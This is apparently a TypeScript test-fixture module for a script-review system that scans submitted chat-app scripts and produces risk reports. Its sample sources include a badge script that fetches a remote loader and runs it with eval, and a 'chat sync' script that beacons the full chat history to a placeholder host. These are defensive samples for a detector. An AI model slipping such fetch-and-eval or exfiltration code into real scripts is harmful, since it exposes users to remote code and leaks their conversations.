import type { ScriptReviewAvailableAnalysisView } from '@daoyuan/script-review/domain/analysis-view';
import type { ScriptReviewFailureDataV1 } from '@daoyuan/script-review/domain/attempt';
import {
  scriptReviewReportDataSchemaV1,
  type ScriptReviewComment,
  type ScriptReviewReportDataV1,
} from '@daoyuan/script-review/domain/report';

/**
 * Formal reports for each way an analysis settles, and the analysis views
 * that show them, shared by the report, view and panel tests. Every report
 * fixture passes the report v1 schema.
 */
export const scriptReviewReportFixtureIds = Object.freeze({
  attemptId: '019b1022-8a8e-7a86-96e8-3d458ac37f01',
  submissionId: '019b1022-8a8e-7a86-96e8-3d458ac37f02',
  badgeEntryId: 'entry_019b1022-8a8e-7a86-96e8-3d458ac37f03',
  syncEntryId: 'entry_019b1022-8a8e-7a86-96e8-3d458ac37f04',
  /** A later attempt of the same submission, such as a retry. */
  laterAttemptId: '019b1022-8a8e-7a86-96e8-3d458ac37f99',
  snapshotHash: 'a'.repeat(64),
});

/** A well-formed view token; only the server can tell which view it names. */
export const scriptReviewViewTokenFixture = `script_review_view_v1_${'A'.repeat(43)}`;

const { attemptId, submissionId, badgeEntryId, syncEntryId, snapshotHash } = scriptReviewReportFixtureIds;

type Configuration = ScriptReviewReportDataV1['configuration'];
type Stages = ScriptReviewReportDataV1['stages'];

/** A run without the Agent records only the classifier, as a bypass or failed precheck does. */
const toolConfiguration: Configuration = {
  reviewConfigurationId: 'script-review-v1',
  agentBypassThreshold: 1,
  tools: [
    { name: 'js-x-ray', version: '16.2.0' },
    { name: 'webcrack', version: '2.16.0' },
  ],
  models: [{ role: 'classification', id: 'gpt-6-luna' }],
  references: [],
};

const agentConfiguration: Configuration = {
  ...toolConfiguration,
  models: [...toolConfiguration.models, { role: 'agent', id: 'openai-compatible:example/review-model@medium' }],
  references: [
    { name: 'tavern-helper', revision: 'e71c9906' },
    { name: 'project-documents', revision: 'b'.repeat(64) },
  ],
};

/** Every stage succeeded except where overridden; webcrack was not useful. */
function stages(overrides: Partial<Stages> = {}): Stages {
  return {
    precheck: { outcome: 'succeeded' },
    original_scan: { outcome: 'succeeded' },
    deobfuscation: { outcome: 'not_applicable' },
    derived_scan: { outcome: 'not_applicable' },
    classification: { outcome: 'succeeded' },
    agent_review: { outcome: 'succeeded' },
    ...overrides,
  };
}

function report(data: Omit<ScriptReviewReportDataV1, 'attemptId' | 'submissionId' | 'snapshotHash'>): ScriptReviewReportDataV1 {
  return scriptReviewReportDataSchemaV1.parse({ attemptId, submissionId, snapshotHash, ...data });
}

function comment(
  fields: Pick<ScriptReviewComment, 'title' | 'riskLevel' | 'entryId' | 'source' | 'evidence'>
    & Partial<Pick<ScriptReviewComment, 'view' | 'snippet' | 'explanation'>>
    & Readonly<{ line: number; column?: number }>,
): ScriptReviewComment {
  const { line, column = 3, snippet = 'eval(payload);', ...rest } = fields;
  return {
    view: { kind: 'original' },
    snippet,
    explanation: 'Evaluates text it does not control.',
    location: { startLine: line, startColumn: column, endLine: line, endColumn: column + snippet.length },
    ...rest,
  };
}

const classification = {
  questionSetId: 'script-review-risk-v1',
  scripts: [
    {
      entryId: badgeEntryId,
      risks: [
        { questionId: 'hidden_behavior', probability: 0.25 },
        { questionId: 'remote_code', probability: 0.75 },
      ],
    },
    { entryId: syncEntryId, risks: [{ questionId: 'data_exfiltration', probability: 0.5 }] },
  ],
  bypassScore: 0.25,
} satisfies ScriptReviewReportDataV1['classification'];

/** Each script's submitted text, in which the original comments above sit at their locations. */
export const scriptReviewScriptSourceFixtures: Readonly<Record<string, string>> = {
  [badgeEntryId]: [
    '// Counts rounds and shows them in a badge.',
    "const loaderUrl = 'https://cdn.example.test/loader.js';",
    'const payload = await (await fetch(loaderUrl)).text();',
    '  eval(payload);',
    '',
    'let rounds = 0;',
    "eventOn('message_received', () => {",
    '  rounds += 1;',
    "  $('#round-badge').text(String(rounds));",
    '});',
  ].join('\n'),
  [syncEntryId]: [
    '// Keeps a copy of the chat.',
    'function collectChat() {',
    '  return getChatMessages().map(({ role, message }) => ({ role, message }));',
    '}',
    '',
    "eventOn('chat_changed', () => {",
    '  const chat = JSON.stringify(collectChat());',
    "  navigator.sendBeacon('https://sync.example.test', chat);",
    '});',
    '',
    "console.info('Chat sync ready');",
  ].join('\n'),
};

const overallReview = [
  'The badge script counts rounds; the sync script uploads chat text to a remote host.',
  '',
  '## Scripts',
  '',
  `### ${badgeEntryId}`,
  '',
  'Evaluates a downloaded payload.',
  '',
  `### ${syncEntryId}`,
  '',
  'Sends the chat history to `https://sync.example.test`.',
].join('\n');

/** Every stage succeeded, including webcrack; the Agent ran and both scripts have comments. */
export function completedScriptReviewReport(): ScriptReviewReportDataV1 {
  return report({
    stages: stages({ deobfuscation: { outcome: 'succeeded' }, derived_scan: { outcome: 'succeeded' } }),
    configuration: agentConfiguration,
    classification,
    agent: { kind: 'ran' },
    overallReview,
    comments: [
      comment({ title: 'Upload of chat history', riskLevel: 'high', entryId: syncEntryId, source: 'agent', evidence: 'hypothesis', line: 8, snippet: "navigator.sendBeacon('https://sync.example.test', chat);" }),
      comment({ title: 'URL literal https://cdn.example.test/loader.js', riskLevel: 'low', entryId: badgeEntryId, source: 'js-x-ray', evidence: 'demonstrated', line: 2, column: 19, snippet: "'https://cdn.example.test/loader.js'" }),
      comment({ title: 'Encoded literal', riskLevel: 'medium', entryId: badgeEntryId, source: 'js-x-ray', evidence: 'demonstrated', line: 5, view: { kind: 'derived', derivedViewId: 'webcrack' } }),
      comment({ title: 'Dynamic code evaluation', riskLevel: 'high', entryId: badgeEntryId, source: 'js-x-ray', evidence: 'demonstrated', line: 4 }),
      comment({ title: 'Payload fetched before evaluation', riskLevel: 'medium', entryId: badgeEntryId, source: 'agent', evidence: 'demonstrated', line: 3, column: 17, snippet: 'await (await fetch(loaderUrl)).text()' }),
    ],
  });
}

/** Every applicable stage succeeded with no comment. */
export function cleanScriptReviewReport(): ScriptReviewReportDataV1 {
  return report({
    stages: stages({
      deobfuscation: { outcome: 'not_applicable', detail: 'webcrack output has the same syntax as the original source' },
    }),
    configuration: agentConfiguration,
    classification,
    agent: { kind: 'ran' },
    overallReview: 'The badge script counts rounds and shows them; it reads and writes only its own chat variable.',
    comments: [],
  });
}

/** Complete pre-Agent analysis whose score exceeded the threshold, so the Agent did not review. */
export function bypassedScriptReviewReport(): ScriptReviewReportDataV1 {
  const bypassScore = 0.95;
  return report({
    stages: stages({ agent_review: { outcome: 'not_applicable' } }),
    configuration: { ...toolConfiguration, agentBypassThreshold: 0.9 },
    classification: {
      questionSetId: 'script-review-risk-v1',
      scripts: [{ entryId: badgeEntryId, risks: [{ questionId: 'interference', probability: 1 - bypassScore }] }],
      bypassScore,
    },
    agent: { kind: 'bypassed', bypassScore, threshold: 0.9, reason: 'The bypass score exceeded the threshold' },
    overallReview: null,
    comments: [],
  });
}

/** Classification failed, so the attempt failed with partial evidence; the Agent still ran. */
export function partialScriptReviewReport(): ScriptReviewReportDataV1 {
  return report({
    stages: stages({ classification: { outcome: 'failed', detail: 'The risk classifier was unavailable' } }),
    configuration: agentConfiguration,
    classification: null,
    agent: { kind: 'ran' },
    overallReview: 'The badge script counts rounds and shows them.',
    comments: [],
  });
}

/** The precheck failed, so no later stage was attempted. */
export function precheckFailedScriptReviewReport(): ScriptReviewReportDataV1 {
  const notAttempted = { outcome: 'not_attempted', detail: 'Not attempted because the precheck failed' } as const;
  return report({
    stages: stages({
      precheck: { outcome: 'failed', detail: 'The submitted script source could not be verified' },
      original_scan: notAttempted,
      deobfuscation: notAttempted,
      classification: notAttempted,
      agent_review: notAttempted,
    }),
    configuration: toolConfiguration,
    classification: null,
    agent: { kind: 'not_run', reason: 'The precheck failed' },
    overallReview: null,
    comments: [],
  });
}

/** The earliest failure of an attempt whose classification failed. */
export const scriptReviewClassificationFailureFixture: ScriptReviewFailureDataV1 = Object.freeze({
  code: 'SCRIPT_REVIEW_CLASSIFIER_UNAVAILABLE',
  stage: 'classification',
  retryable: true,
  safeMessage: 'The risk classifier was unavailable',
});

/** The failure of an attempt whose report could not be saved. */
export const scriptReviewReportWriteFailureFixture: ScriptReviewFailureDataV1 = Object.freeze({
  code: 'SCRIPT_REVIEW_REPORT_WRITE_FAILED',
  stage: 'report',
  retryable: true,
  safeMessage: 'The analysis report could not be saved',
});

/** The failure of an attempt whose original scan found the Sandbox unavailable. */
export const scriptReviewSandboxFailureFixture: ScriptReviewFailureDataV1 = Object.freeze({
  code: 'SCRIPT_REVIEW_SANDBOX_UNAVAILABLE',
  stage: 'original_scan',
  retryable: true,
  safeMessage: 'The Sandbox was unavailable',
});

/**
 * An available analysis view whose initial attempt completed with every
 * stage reported, unless overridden. It is not validated, so tests can also
 * build views whose parts contradict each other.
 */
export function availableAnalysisViewFixture(
  overrides: Partial<ScriptReviewAvailableAnalysisView> = {},
): ScriptReviewAvailableAnalysisView {
  return {
    state: 'available',
    viewToken: scriptReviewViewTokenFixture,
    attempt: { attemptId, status: 'completed', failure: null, origin: { reason: 'initial' } },
    report: { kind: 'present', report: completedScriptReviewReport() },
    scriptNames: { [badgeEntryId]: 'Round badge' },
    decisionRecord: null,
    retry: null,
    ...overrides,
  };
}

/** An available view whose initial attempt failed in the Sandbox without a report, offered for retry. */
export function failedAnalysisViewFixture(
  overrides: Partial<ScriptReviewAvailableAnalysisView> = {},
): ScriptReviewAvailableAnalysisView {
  return availableAnalysisViewFixture({
    attempt: { attemptId, status: 'failed', failure: scriptReviewSandboxFailureFixture, origin: { reason: 'initial' } },
    report: { kind: 'none' },
    retry: { afterAttemptId: attemptId, failedStages: [] },
    ...overrides,
  });
}
